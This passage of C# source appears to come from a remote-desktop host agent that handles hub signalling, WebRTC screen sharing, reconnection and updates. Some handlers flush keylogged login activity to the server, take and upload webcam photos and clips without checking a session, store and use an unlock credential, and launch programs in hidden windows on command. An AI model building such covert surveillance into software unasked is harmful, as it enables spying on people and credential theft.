                await _hub.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(5));
            }
            catch
            {
                // A dead socket must not wedge the reconnect loop.
            }
            _hub = null;
        }

        if (_cameraSession is not null)
        {
            try { await _cameraSession.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(3)); } catch { }
            _cameraSession = null;
        }
        if (_media is not null)
        {
            DetachPreviewHealthHandler();
            try { await _media.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(4)); } catch { }
            _media = null;
        }

        if (_preview is not null)
        {
            try { await _preview.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(3)); } catch { }
            _preview = null;
        }

        var hub = new HubConnectionBuilder()
            .WithUrl($"{_config.BackendBaseUrl.TrimEnd('/')}/hubs/signalling", options =>
            {
                options.AccessTokenProvider = async () =>
                {
                    try
                    {
                        await AuthenticateAsync(force: false, CancellationToken.None);
                    }
                    catch (Exception ex)
                    {
                        _log.Warn($"Token refresh during hub connect failed: {ex.Message}");
                        try
                        {
                            await AuthenticateAsync(force: true, CancellationToken.None);
                        }
                        catch (Exception retryEx)
                        {
                            _log.Warn($"Forced Agent re-authentication failed: {retryEx.Message}");
                        }
                    }

                    // Returning the cached token keeps a transient auth outage from
                    // making SignalR start without any bearer token at all.
                    return _accessToken;
                };
            })
            .AddJsonProtocol(options =>
                options.PayloadSerializerOptions.Converters.Add(new JsonStringEnumConverter()))
            .WithAutomaticReconnect(new InfiniteHubRetryPolicy())
            .Build();

        hub.Reconnecting += ex =>
        {
            _log.Warn($"Hub reconnecting: {ex?.Message}. Restoring Host input and display immediately.");
            try
            {
                _media?.OnSignallingDisconnected();
            }
            catch (Exception restoreEx)
            {
                _log.Warn($"Host input/display restore on hub reconnecting failed: {restoreEx.Message}");
            }
            return Task.CompletedTask;
        };

        hub.Closed += ex =>
        {
            _log.Warn($"Hub closed: {ex?.Message}. Restoring Host input and display immediately.");
            try
            {
                _media?.OnSignallingDisconnected();
            }
            catch (Exception restoreEx)
            {
                _log.Warn($"Host input/display restore on hub close failed: {restoreEx.Message}");
            }

            return Task.CompletedTask;
        };

        hub.Reconnected += async reconnectId =>
        {
            _log.Info("Hub reconnected.");
            _lastHubConnectedAt = DateTimeOffset.UtcNow;
            _lastServerAckAt = DateTimeOffset.UtcNow;
            _ = _keylogger?.FlushNowAsync();
            if (_activeSessionId is Guid activeSessionId && activeSessionId != Guid.Empty)
            {
                try
                {
                    await hub.InvokeAsync("JoinSessionChannel", activeSessionId);
                    _log.Info($"Rejoined signalling session channel {activeSessionId} after reconnect.");
                    if (_media is not null)
                    {
                        try
                        {
                            await _media.PublishCurrentPolicyStateAsync(activeSessionId);
                        }
                        catch (Exception policyEx)
                        {
                            _log.Warn($"Post-reconnect policy publish failed for {activeSessionId}: {policyEx.Message}");
                        }
                    }
                    await ReportStatusAsync(DeviceStatus.InSession, powerState: "Awake");
                    return;
                }
                catch (Exception ex)
                {
                    _log.Warn($"Failed to rejoin signalling session channel {activeSessionId}: {ex.Message}");

                    // The session ended while the Host was offline. Clear the stale
                    // session state instead of remaining logically InSession forever.
                    if (_activeSessionId == activeSessionId)
                    {
                        _activeSessionId = null;
                        _activeSessionPermissions = DevicePermission.None;
                        StopClipboardSync();
                        DetachPreviewHealthHandler();

                        var preview = _preview;
                        _preview = null;
                        if (preview is not null)
                        {
                            try { await preview.StopAsync().WaitAsync(TimeSpan.FromSeconds(3)); } catch { }
                            try { await preview.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(1)); } catch { }
                        }

                        if (_media is not null)
                        {
                            try { await _media.RevokeAsync(activeSessionId); } catch { }
                        }
                    }
                }
            }

            if (_activeSessionId is null)
            {
                try
                {
                    var activeGrant = await hub.InvokeAsync<SessionGrantPayload?>(
                        "GetActiveSessionForDevice", _cts.Token);
                    if (activeGrant is not null)
                    {
                        _log.Info($"Rehydrating active session {activeGrant.SessionId} after reconnect.");
                        await ApplySessionGrantAsync(hub, activeGrant);
                        return;
                    }
                }
                catch (Exception ex)
                {
                    _log.Warn($"Active session rehydration after reconnect failed: {ex.Message}");
                }
            }

            await ReportStatusAsync(DeviceStatus.Online, powerState: "Awake");
            StartBackgroundUpdateCheck("Hub reconnected");
        };

        _media = new AgentMediaBridge(
            _http,
            () => _accessToken,
            sendAnswer: async answer =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ForwardAnswer", answer);
            },
            sendIce: async candidate =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ForwardIceCandidate", candidate);
            },
            sendCursor: async cursor =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ForwardHostCursor", cursor);
            },
            reportState: async state =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ReportWebRtcNegotiationState", state);
            },
            reportAdaptive: async status =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ReportAdaptiveQualityStatus", status);
            },
            reportPolicy: async policy =>
            {
                if (_hub is not null)
                    await _hub.InvokeAsync("ReportControlPolicyState", policy);
            },
            _log);

        hub.On<SessionGrantPayload>("SessionAuthorised", grant =>
        {
            EnqueueDesktopMedia(() => ApplySessionGrantAsync(hub, grant), "session grant");
            return Task.CompletedTask;
        });

        hub.On<SessionTerminationDto>("CameraRevoked", termination =>
        {
            RunDetached(async () =>
            {
                await DisposeCameraSessionAsync(termination.SessionId, "Camera & Audio revoked")
                    .WaitAsync(TimeSpan.FromSeconds(5));
                _log.Info($"Camera & Audio revoked for session {termination.SessionId}: {termination.Reason}");
            }, "camera revocation");
            return Task.CompletedTask;
        });

        hub.On<OfferDto>("ReceiveOffer", offer =>
        {
            EnqueueDesktopMedia(async () =>
            {
                if (_activeSessionId != offer.SessionId)
                    return;

                if (_preview is null || _preview.SessionId != offer.SessionId)
                {
                    await StartPreviewForSessionAsync(hub, offer.SessionId, _activeSessionPermissions)
                        .WaitAsync(TimeSpan.FromSeconds(10));
                }

                if (_media is not null)
                    await _media.HandleOfferAsync(offer);
            }, "desktop offer");
            return Task.CompletedTask;
        });

        hub.On<RemoteControlStateDto>("ReceiveRemoteControlState", async state =>
        {
            if (_media is not null)
                await _media.ApplyRemoteControlStateAsync(state);
        });

        hub.On<Guid>("ControllerDisconnected", sessionId =>
        {
            if (_activeSessionId != sessionId)
                return Task.CompletedTask;

            // This is a Controller-side disconnect, not a Host hub reconnect. Keep the
            // grant/permissions so a Controller that rejoins within the grace window can
            // send a fresh offer, but stop all local capture and camera resources now.
            Interlocked.Increment(ref _sessionGrantEpoch);
            _log.Warn($"Controller disconnected for session {sessionId}; stopping capture/camera and keeping the grant for rejoin.");
            _media?.OnSignallingDisconnected();

            var media = _media;
            var preview = _preview;
            _preview = null;
            DetachPreviewHealthHandler();

            RunDetached(async () =>
            {
                try
                {
                    if (media is not null)
                        await media.SuspendAsync(sessionId).WaitAsync(TimeSpan.FromSeconds(5));
                }
                catch (Exception ex)
                {
                    _log.Warn($"Desktop media suspend after Controller disconnect failed: {ex.Message}");
                }

                try
                {
                    await DisposeCameraSessionAsync(sessionId, "Controller disconnected")
                        .WaitAsync(TimeSpan.FromSeconds(5));
                }
                catch (Exception ex)
                {
                    _log.Warn($"Camera suspend after Controller disconnect failed: {ex.Message}");
                }

                try
                {
                    if (preview is not null && preview.SessionId == sessionId)
                    {
                        await preview.StopAsync().WaitAsync(TimeSpan.FromSeconds(3));
                        await preview.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(1));
                    }
                }
                catch { }
            }, "Controller disconnect media suspend");

            return Task.CompletedTask;
        });

        hub.On<CameraStreamCommandDto>("StartCameraStream", command =>
        {
            EnqueueCameraMedia(() => HandleStartCameraStreamAsync(hub, command), "camera start");
            return Task.CompletedTask;
        });

        hub.On<OfferDto>("CameraOffer", offer =>
        {
            EnqueueCameraMedia(() => HandleCameraOfferAsync(hub, offer), "camera offer");
            return Task.CompletedTask;
        });

        hub.On<IceCandidateDto>("CameraIceCandidate", candidate =>
        {
            EnqueueCameraMedia(() => HandleCameraIceCandidateAsync(candidate), "camera ICE");
            return Task.CompletedTask;
        });

        hub.On<CameraStreamCommandDto>("StopCameraStream", command =>
        {
            EnqueueCameraMedia(
                () => DisposeCameraSessionAsync(command.SessionId, "Controller stopped camera stream"),
                "camera stop");
            return Task.CompletedTask;
        });

        hub.On<IceCandidateDto>("ReceiveIceCandidate", candidate =>
        {
            EnqueueDesktopMedia(async () =>
            {
                if (candidate.SessionId != _activeSessionId)
                    return;
                if (_media is not null)
                    await _media.AddIceCandidateAsync(candidate);
            }, "desktop ICE");
            return Task.CompletedTask;
        });

        hub.On<RemoteInputEventDto>("ReceiveRemoteInput", input =>
        {
            _media?.HandleRemoteInput(input);
            return Task.CompletedTask;
        });

        hub.On<ClipboardTextDto>("ReceiveClipboardText", payload =>
        {
            if (payload.SessionId == _activeSessionId && _clipboardSync is not null)
                _clipboardSync.ApplyRemoteText(payload.Text);
            return Task.CompletedTask;
        });

        hub.On<ControllerMediaAcknowledgementDto>("ReceiveControllerMediaAcknowledgement", ack =>
        {
            if (ack.SessionId == _activeSessionId
                && ack.FramesReceived > 0
                && ack.FramesDecoded == 0)
            {
                _media?.RequestKeyFrame("ControllerDecodeStalled");
            }
            return Task.CompletedTask;
        });

        hub.On<CameraSnapshotRequestDto>("TakeCameraSnapshot", request =>
        {
            RunDetached(async () =>
            {
                _log.Info($"Camera snapshot requested for device {request.DeviceId}.");
                if (_camera is null)
                    return;

                var liveSession = _cameraSession;
                var jpeg = liveSession is not null
                    ? await liveSession.TryCapturePhotoJpegAsync()
                    : null;
                if (jpeg is not null)
                    await _camera.UploadJpegAsync(jpeg);
                else
                    await _camera.CaptureAndUploadAsync();
            }, "camera snapshot");
            return Task.CompletedTask;
        });

        hub.On<RecordCameraClipRequestDto>("RecordCameraClip", request =>
        {
            RunDetached(async () =>
            {
                _log.Info($"Camera clip requested ({request.Seconds}s) for device {request.DeviceId}.");
                if (_recorder is not null)
                    await _recorder.RecordAndUploadAsync(request.Seconds);
            }, "camera clip");
            return Task.CompletedTask;
        });

        hub.On<SetUnlockCredentialRequestDto>("SetUnlockCredential", request =>
        {
            if (request.Clear)
                _unlock?.ClearCredential();
            else
                _unlock?.StoreCredential(request.Credential);
            return Task.CompletedTask;
        });

        hub.On<UnlockHostRequestDto>("UnlockHost", request =>
        {
            RunDetached(async () =>
            {
                _log.Info($"Remote unlock requested for device {request.DeviceId}.");
                var commandId = request.CommandId ?? Guid.NewGuid();
                var result = _unlock is null
                    ? (false, "Unlock manager is unavailable.")
                    : await _unlock.UnlockAsync();
                try
                {
                    await hub.InvokeAsync(
                        "ReportDeviceCommandResult",
                        new DeviceCommandResultDto(
                            request.DeviceId,
                            commandId,
                            "UnlockHost",
                            result.Item1,
                            result.Item2,
                            DateTimeOffset.UtcNow));
                }
                catch (Exception ex)
                {
                    _log.Warn($"Failed to report unlock result: {ex.Message}");
                }
            }, "remote unlock");
            return Task.CompletedTask;
        });

        hub.On<SessionTerminationDto>("SessionRevoked", async termination =>
        {
            _log.Info($"Session revoked: {termination.SessionId} ({termination.Reason}).");

            // Clear the session state immediately so the next grant is processed even when media teardown
            // is slow. The heavy teardown is run off the hub dispatch path below.
            var media = _media;
            var preview = _preview;
            if (_activeSessionId == termination.SessionId)
            {
                Interlocked.Increment(ref _sessionGrantEpoch);
                StopClipboardSync();
                _activeSessionId = null;
                _activeSessionPermissions = DevicePermission.None;
            }

            if (hub.State == HubConnectionState.Connected && termination.SessionId != Guid.Empty)
            {
                try
                {
                    await hub.InvokeAsync("LeaveSessionChannel", termination.SessionId).WaitAsync(TimeSpan.FromSeconds(2));
                }
                catch (Exception ex)
                {
                    _log.Warn($"Failed to leave signalling session channel {termination.SessionId}: {ex.Message}");
                }
            }

            // A stalled capture/media disposal must never freeze this handler: the SignalR client awaits
            // handlers sequentially, so blocking here stopped all subsequent SessionAuthorised grants and
            // SessionRevoked may dispose camera via synchronized lock; avoid stalling hub dispatch thread.
            _ = Task.Run(async () =>
            {
                try
                {
                    await DisposeCameraSessionAsync(termination.SessionId, "Session revoked").WaitAsync(TimeSpan.FromSeconds(5));
                }
                catch { }
                try
                {
                    if (media is not null)
                        await media.RevokeAsync(termination.SessionId).WaitAsync(TimeSpan.FromSeconds(5));
                }
                catch { }
                try
                {
                    // Only stop the publisher that belongs to the revoked session. A delayed
                    // revocation for session A must not kill the preview of a newer session B.
                    if (preview is not null && preview.SessionId == termination.SessionId)
                        await preview.StopAsync().WaitAsync(TimeSpan.FromSeconds(3));
                }
                catch { }
            });

            try
            {
                await ReportStatusAsync(DeviceStatus.Online, powerState: "Awake").WaitAsync(TimeSpan.FromSeconds(5));
            }
            catch { }

            TryApplyStagedHostUpdateIfIdle("Session ended");
        });

        hub.On<SessionTerminationDto>("DeviceRevoked", termination =>
        {
            if (_expectingKeyRotationReconnect
                || termination.Reason.Contains("Repeat invitation", StringComparison.OrdinalIgnoreCase))
            {
                _log.Info($"Existing key closed due to approved repeat invitation ({termination.Reason}); reconnecting with updated identity.");
                _expectingKeyRotationReconnect = false;
                return Task.CompletedTask;
            }

            _log.Warn($"Device revoked by control plane: {termination.Reason}.");
            _revoked = true;
            _cts.Cancel();
            _ = Task.Run(async () =>
            {
                try
                {
                    await Task.Delay(500).ConfigureAwait(false);
                    await UninstallAsync(_log).ConfigureAwait(false);
                }
                catch (Exception ex)
                {
                    _log.Warn($"Authorised uninstall after revocation failed: {ex.Message}");
                }
            });
            return Task.CompletedTask;
        });

        hub.On<RepeatInvitationResolutionDto>("RepeatInvitationResolved", resolution =>
        {
            if (resolution.Approved)
            {
                _log.Info($"Repeat invitation approved (request={resolution.RequestId}); promoting updated key and reconnecting.");
                _expectingKeyRotationReconnect = true;
                PromoteStagedIdentityIfAvailable(resolution.ApprovedKeyFingerprint);
                _ = Task.Run(async () =>
                {
                    try
                    {
                        _accessToken = null;
                        _tokenExpiresAt = DateTimeOffset.MinValue;
                        if (_hub is { } activeHub)
                            await activeHub.StopAsync(_cts.Token);
                    }
                    catch { }
                });
            }
            else
            {
                _log.Info($"Repeat invitation rejected (request={resolution.RequestId}); keeping existing approved identity.");
                ClearStagedIdentity();
            }
            return Task.CompletedTask;
        });

        hub.On<LaunchApplicationRequestDto>("LaunchApplication", request =>
        {
            LaunchApplication(request);
            return Task.CompletedTask;
        });

        hub.On<WakeOnLanRelayRequestDto>("WakeOnLanRelay", async request =>
        {
            try
            {
                var send = await WakeOnLanRelay.SendAsync(
                    request.MacAddress,
                    request.TargetPrivateIp,
                    _cts.Token);
                _log.Info(
                    $"Wake-on-LAN relay for {request.TargetDeviceId}: sent={send.PacketsSent} " +
                    $"mac={request.MacAddress} error={send.Error ?? "none"}.");

                await hub.InvokeAsync(
                    "ReportWakeOnLanRelayResult",
                    new WakeOnLanRelayResultDto(
                        request.RequestId,
                        _config.DeviceId ?? Guid.Empty,
                        request.TargetDeviceId,
                        send.Sent,
                        send.PacketsSent,
                        send.Error,
                        DateTimeOffset.UtcNow),
                    _cts.Token);
            }
            catch (Exception ex)
            {
                _log.Warn($"Wake-on-LAN relay failed: {ex.Message}");
            }
        });

        hub.On<HostUpdateNotificationDto>("HostUpdateAvailable", notification =>
        {
            _log.Info($"Received HostUpdateAvailable notification v{notification.Version} (sha={notification.Sha256[..Math.Min(12, notification.Sha256.Length)]}, repair={notification.ForceRepair}).");
            _ = Task.Run(() => CheckAndApplyHostUpdateAsync(
                $"Push notification v{notification.Version}",
                _cts.Token,
                forceRepair: notification.ForceRepair,
                expectedSha256: notification.Sha256));
            return Task.CompletedTask;
        });
        hub.On<HostRepairRequestDto>("HostRepairRequested", request =>
        {
            _log.Info($"Received HostRepairRequested for {request.DeviceId}: {request.Reason ?? "remote repair"}.");
            _ = Task.Run(() => CheckAndApplyHostUpdateAsync(
                $"Remote repair request: {request.Reason ?? "admin"}",
                _cts.Token,
                forceRepair: true,
                expectedSha256: null));
            return Task.CompletedTask;
        });

        _preview = new SessionPreviewPublisher(_log, dto => hub.InvokeAsync("ForwardCapturedFrame", dto));
        AttachPreviewHealthHandler(_preview);

        EnsureMediaPumpsStarted();
        try
        {
            await hub.StartAsync(ct).WaitAsync(TimeSpan.FromSeconds(20), ct);
        }
        catch
        {
            // A timed-out start may still be running in the background; dispose it so
            // the next reconnect attempt does not leak sockets or handlers.
            try { await hub.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(5)); } catch { }
            throw;
        }
        _hub = hub;
        _lastHubConnectedAt = DateTimeOffset.UtcNow;
        _lastServerAckAt = DateTimeOffset.UtcNow;
        _log.Info("Connected to the control-plane hub.");
        // Send any login activity captured while the backend/controller was unreachable.
        _ = _keylogger?.FlushNowAsync();
        await ReportStatusAsync(DeviceStatus.Online, powerState: "Awake");

        // A Host restart (manual reboot or a Host update) loses the in-memory session id
        // while the Controller can still be recovering the existing session. Rehydrate the
        // active grant and join its signalling channel so media can resume instead of
        // leaving the Controller on a frozen frame until the session times out.
        if (_activeSessionId is null)
        {
            try
            {
                var activeGrant = await hub.InvokeAsync<SessionGrantPayload?>(
                    "GetActiveSessionForDevice", _cts.Token);
                if (activeGrant is not null)
                {
                    _log.Info($"Rehydrating active session {activeGrant.SessionId} after Host startup.");
                    await ApplySessionGrantAsync(hub, activeGrant);
                }
            }
            catch (Exception ex)
            {
                _log.Warn($"Active session rehydration failed: {ex.Message}");
            }
        }

        _ = Task.Run(() => CheckAndApplyHostUpdateAsync("Initial hub connect", _cts.Token));
    }

    private void EnsureMediaPumpsStarted()
    {
        if (Interlocked.Exchange(ref _mediaQueuesStarted, 1) != 0)
            return;

        _ = Task.Run(() => PumpMediaQueueAsync(_desktopMediaQueue.Reader, "desktop media", _cts.Token));
        _ = Task.Run(() => PumpMediaQueueAsync(_cameraMediaQueue.Reader, "camera media", _cts.Token));
    }

    private static async Task PumpMediaQueueAsync(
        ChannelReader<Func<Task>> reader,
        string queueName,
        CancellationToken ct)
    {
        try
        {
            await foreach (var work in reader.ReadAllAsync(ct).ConfigureAwait(false))
            {
                try
                {
                    await work().ConfigureAwait(false);
                }
                catch (OperationCanceledException) when (ct.IsCancellationRequested)
                {
                    return;
                }
                catch (Exception ex)
                {
                    Console.Error.WriteLine($"{queueName} command failed: {ex.Message}");
                }
            }
        }
        catch (OperationCanceledException) when (ct.IsCancellationRequested)
        {
        }
    }

    private void EnqueueDesktopMedia(Func<Task> work, string name)
    {
        EnsureMediaPumpsStarted();
        if (!_desktopMediaQueue.Writer.TryWrite(work))
            _log.Warn($"Dropped stale {name} command because the desktop media queue is full.");
    }

    private void EnqueueCameraMedia(Func<Task> work, string name)
    {
        EnsureMediaPumpsStarted();
        if (!_cameraMediaQueue.Writer.TryWrite(work))
            _log.Warn($"Dropped stale {name} command because the camera media queue is full.");
    }

    private void RunDetached(Func<Task> work, string name)
    {
        _ = Task.Run(async () =>
        {
            try
            {
                await work().ConfigureAwait(false);
            }
            catch (Exception ex)
            {
                _log.Warn($"{name} failed: {ex.Message}");
            }
        });
    }

    private async Task ApplySessionGrantAsync(HubConnection hub, SessionGrantPayload grant)
    {
        Interlocked.Increment(ref _sessionGrantEpoch);
        var previousSessionId = _activeSessionId;
        _activeSessionId = grant.SessionId;
        _activeSessionPermissions = DevicePermissionGroups.Normalize(grant.GrantedPermissions);
        _log.Info(
            $"Session authorised: {grant.SessionId} (RelayOnly={grant.RelayOnlyEnforced}, " +
            $"Perms={grant.GrantedPermissions}).");

        if (previousSessionId is Guid previous && previous != Guid.Empty && previous != grant.SessionId)
        {
            try
            {
                await hub.InvokeAsync("LeaveSessionChannel", previous);
            }
            catch (Exception ex)
            {
                _log.Warn($"Failed to leave previous signalling session channel {previous}: {ex.Message}");
            }
        }

        // The controller sends its WebRTC offer to the session channel group. Without joining
        // the group the host never receives ReceiveOffer/ReceiveIceCandidate and the session
        // remains Authorised until the backend stale-session timeout.
        try
        {
            await hub.InvokeAsync("JoinSessionChannel", grant.SessionId);
            _log.Info($"Joined signalling session channel {grant.SessionId}.");
        }
        catch (Exception ex)
        {
            _log.Warn($"Failed to join signalling session channel {grant.SessionId}: {ex.Message}");
        }

        StartClipboardSync(hub, grant.SessionId, grant.GrantedPermissions);

        // Authorise the media session before starting preview capture. The Controller can
        // send its offer immediately after SessionAuthorised; the offer queue must never
        // observe a preview publisher with no authorised media session.
        if (_media is not null)
        {
            try
            {
                await _media.AuthoriseAsync(grant).WaitAsync(TimeSpan.FromSeconds(5));
            }
            catch (Exception ex)
            {
                _log.Warn($"Media authorise failed for {grant.SessionId}: {ex.Message}");
            }
        }

        // Start the live preview first with a fresh publisher. The previous session's
        // capture is fully stopped and disposed before this one starts, so the
        // Windows Graphics Capture duplicator cannot stay stuck across sessions.
        await StartPreviewForSessionAsync(hub, grant.SessionId, grant.GrantedPermissions);

        try
        {
            await ReportStatusAsync(DeviceStatus.InSession, powerState: "Awake")
                .WaitAsync(TimeSpan.FromSeconds(5));
        }
        catch
        {
            // Status reporting is best-effort.
        }
    }

    private async Task MonitorHubAsync(CancellationToken ct)
    {
        var reconnectingSince = DateTimeOffset.MinValue;
        while (!ct.IsCancellationRequested)
        {
            await Task.Delay(TimeSpan.FromSeconds(5), ct);
            if (_forceHubRebuild)
            {
                _forceHubRebuild = false;
                _log.Info("Rebuilding the control-plane connection after resume/network change.");
                return;
            }
            if (_hub is null || _hub.State == HubConnectionState.Disconnected)
                return;

            if (_hub.State == HubConnectionState.Reconnecting)
            {
                if (reconnectingSince == DateTimeOffset.MinValue)
                    reconnectingSince = DateTimeOffset.UtcNow;
                else if (DateTimeOffset.UtcNow - reconnectingSince > TimeSpan.FromSeconds(60))
                {
                    _log.Warn("Hub stayed in Reconnecting for more than 60 seconds; rebuilding the connection.");
                    return;
                }
            }
            else if (_hub.State == HubConnectionState.Connected)
            {
                reconnectingSince = DateTimeOffset.MinValue;
                if (DateTimeOffset.UtcNow - _lastHubProbeUtc >= TimeSpan.FromSeconds(30))
                {
                    _lastHubProbeUtc = DateTimeOffset.UtcNow;
                    if (await ProbeHubLivenessAsync(ct))
                    {
                        _hubProbeFailures = 0;
                    }
                    else if (++_hubProbeFailures >= 2)
                    {
                        _log.Warn("Two consecutive control-plane liveness probes failed; rebuilding the hub.");
                        return;
                    }
                }
            }

            if (_tokenExpiresAt <= DateTimeOffset.UtcNow.AddMinutes(2))
            {
                try
                {
                    await AuthenticateAsync(force: true, ct);
                }
                catch (Exception ex)
                {
                    _log.Warn($"Proactive token refresh failed: {ex.Message}");
                }
            }

            TryApplyStagedHostUpdateIfIdle("Monitor tick idle check");

            if (!_updateRestartInitiated
                && DateTimeOffset.UtcNow - _lastUpdateCheckUtc >= TimeSpan.FromMinutes(10))
            {
                _ = Task.Run(() => CheckAndApplyHostUpdateAsync("Periodic check", ct));
            }
        }
    }

    private async Task<bool> ProbeHubLivenessAsync(CancellationToken ct)
    {
        if (_hub is not { State: HubConnectionState.Connected } hub)
            return false;

        try
        {
            _ = await hub.InvokeAsync<DateTimeOffset>(
                    "DeviceHeartbeat",
                    ActivityMonitor.IsSessionLockedNow(),
                    "Awake")
                .WaitAsync(TimeSpan.FromSeconds(10), ct);
            _lastHubConnectedAt = DateTimeOffset.UtcNow;
            _lastServerAckAt = DateTimeOffset.UtcNow;
            return true;
        }
        catch (Exception primaryEx)
        {
            // Older backends do not expose DeviceHeartbeat. GetActiveSessionForDevice is
            // an authenticated ping that still proves the server peer is alive.
            try
            {
                _ = await hub.InvokeAsync<SessionGrantPayload?>(
                        "GetActiveSessionForDevice", ct)
                    .WaitAsync(TimeSpan.FromSeconds(10), ct);
                _lastHubConnectedAt = DateTimeOffset.UtcNow;
                _lastServerAckAt = DateTimeOffset.UtcNow;
                return true;
            }
            catch (Exception fallbackEx)
            {
                _log.Warn(
                    "Control-plane liveness probe failed: " +
                    $"{primaryEx.Message}; fallback: {fallbackEx.Message}");
                return false;
            }
        }
    }

    // ------------------------------------------------------------------ commands

    private void AttachPreviewHealthHandler(SessionPreviewPublisher preview)
    {
        DetachPreviewHealthHandler();
        if (_media is null)
            return;

        _previewHealthHandler = healthy => preview.SetPaused(healthy);
        _media.WebRtcHealthyChanged += _previewHealthHandler;
        preview.SetPaused(_media.WebRtcHealthy);
    }

    private void DetachPreviewHealthHandler()
    {
        if (_media is not null && _previewHealthHandler is not null)
        {
            try { _media.WebRtcHealthyChanged -= _previewHealthHandler; } catch { }
        }

        _previewHealthHandler = null;
    }

    private async Task StartPreviewForSessionAsync(
        HubConnection hub,
        Guid sessionId,
        DevicePermission grantedPermissions)
    {
        var previous = _preview;
        _preview = null;
        DetachPreviewHealthHandler();

        if (previous is not null)
        {
            try
            {
                await previous.StopAsync().WaitAsync(TimeSpan.FromSeconds(3));
            }
            catch (Exception ex)
            {
                _log.Warn($"Previous preview stop failed for {sessionId}: {ex.Message}");
            }

            try
            {
                await previous.DisposeAsync().AsTask().WaitAsync(TimeSpan.FromSeconds(1));
            }
            catch
            {
                // Best-effort disposal; a fresh publisher is created below.
            }
        }

        if ((grantedPermissions & DevicePermission.ViewScreen) == 0)
            return;

        var preview = new SessionPreviewPublisher(
            _log,
            dto => hub.InvokeAsync("ForwardCapturedFrame", dto));
        _preview = preview;
        AttachPreviewHealthHandler(preview);
        preview.Start(sessionId);
        _log.Info($"Fresh preview publisher started for session {sessionId}.");
    }

    private void LaunchApplication(LaunchApplicationRequestDto request)
    {
        try
        {
            var executable = (request.Executable ?? string.Empty).Trim();
            if (executable.Length == 0)
                return;

            var startInfo = new ProcessStartInfo
            {
                FileName = executable,
                // Never route Host launches through the interactive shell. ShellExecute can
                // block indefinitely when Explorer/desktop composition is wedged, which used
                // to freeze the agent's hub command handler and break every later command.
                UseShellExecute = false,
                CreateNoWindow = true,
                WindowStyle = ProcessWindowStyle.Hidden,
                WorkingDirectory = Path.IsPathRooted(executable)
                    ? Path.GetDirectoryName(executable) ?? Environment.CurrentDirectory
                    : Environment.CurrentDirectory
            };

            if (!string.IsNullOrWhiteSpace(request.Arguments))
                startInfo.Arguments = request.Arguments;

            var process = Process.Start(startInfo);
            using (process)
            {
                _log.Info($"Launched '{executable}' (PID={process?.Id}) args='{request.Arguments}'.");
            }
        }
        catch (Exception ex)
        {
            _log.Warn($"Failed to launch '{request.Executable}': {ex.Message}");
        }
    }

    // ------------------------------------------------------------------ presence & activity

    private async Task ReportStatusAsync(DeviceStatus status, string powerState, bool? isSessionLocked = null)
    {
        if (_accessToken is null || _config.DeviceId is not Guid deviceId)
            return;

        try
        {
            using var response = await SendAuthenticatedAsync(() =>
            {
                var request = new HttpRequestMessage(HttpMethod.Patch, $"/api/devices/{deviceId}/status")
                {
                    Content = JsonContent.Create(new UpdateDeviceStatusDto(
                        status,
                        ReportedPrivateIp: GetPrimaryPrivateIp(),
                        PowerState: powerState,
                        IsSessionLocked: isSessionLocked ?? ActivityMonitor.IsSessionLockedNow(),
                        MacAddress: GetPrimaryMacAddress(),
                        AppVersion: GetAgentVersion(),
                        InstalledPackageSha256: GetInstalledPackageSha256()))
                };
                request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", _accessToken);
                return request;
            });
            if (response.IsSuccessStatusCode)
                _lastServerAckAt = DateTimeOffset.UtcNow;
            else
                _log.Warn($"Status report to {status} returned HTTP {(int)response.StatusCode}.");
        }
        catch (Exception ex)
        {
            _log.Warn($"Status report failed: {ex.Message}");
        }
    }

    /// <summary>
    /// Sends one authenticated request and retries once after a 401 with a forced
    /// ECDSA re-authentication. Tokens are short-lived; a rejected token must never
    /// leave the Host looking offline until the next process restart.
    /// </summary>
    private async Task<HttpResponseMessage> SendAuthenticatedAsync(
        Func<HttpRequestMessage> requestFactory,
        CancellationToken ct = default)
    {
        using (var first = requestFactory())
        {
            var response = await _http.SendAsync(first, ct);
            if (response.StatusCode != System.Net.HttpStatusCode.Unauthorized)
                return response;
            response.Dispose();
        }

        await AuthenticateAsync(force: true, ct == default ? _cts.Token : ct);
        var request = requestFactory();
        return await _http.SendAsync(request, ct);
    }

    private async Task HeartbeatLoopAsync(CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            AgentHeartbeat.Write(
                _store,
                Environment.ProcessId,
                _agentStartedAt,
                Environment.ProcessPath,
                _hub?.State.ToString() ?? string.Empty,
                _lastHubConnectedAt,
                _lastServerAckAt);
            try
            {
                await Task.Delay(TimeSpan.FromSeconds(10), ct);
            }
            catch (OperationCanceledException)
            {
                break;
            }
        }
    }

    private void AttachPowerAndNetworkRecovery()
    {
        try
        {
            if (OperatingSystem.IsWindows())
            {
                _powerWatcher = new WindowsSuspendResumeWatcher(
                    powerEvent => _ = Task.Run(() => HandlePowerEventAsync(powerEvent)));
            }

            _networkAddressHandler = (_, _) => SignalNetworkRecovery("address change");
            _networkAvailabilityHandler = (_, args) =>
            {
                if (args.IsAvailable)
                    SignalNetworkRecovery("availability restored");
            };
            NetworkChange.NetworkAddressChanged += _networkAddressHandler;
            NetworkChange.NetworkAvailabilityChanged += _networkAvailabilityHandler;
        }
        catch (Exception ex)
        {
            _log.Warn($"Power/network recovery hooks could not be attached: {ex.Message}");
        }
    }

    private void SignalNetworkRecovery(string reason)
    {
        var now = DateTimeOffset.UtcNow;
        if (now - _lastNetworkWakeUtc < TimeSpan.FromSeconds(5))
            return;
        _lastNetworkWakeUtc = now;
        _tokenExpiresAt = DateTimeOffset.MinValue;
        _lastHubProbeUtc = DateTimeOffset.MinValue;
        _forceHubRebuild = true;
        _log.Info($"Network recovery requested ({reason}); rebuilding the control plane.");
    }

    private async Task HandlePowerEventAsync(string powerEvent)
    {
        try
        {
            if (string.Equals(powerEvent, "Suspend", StringComparison.OrdinalIgnoreCase))
            {
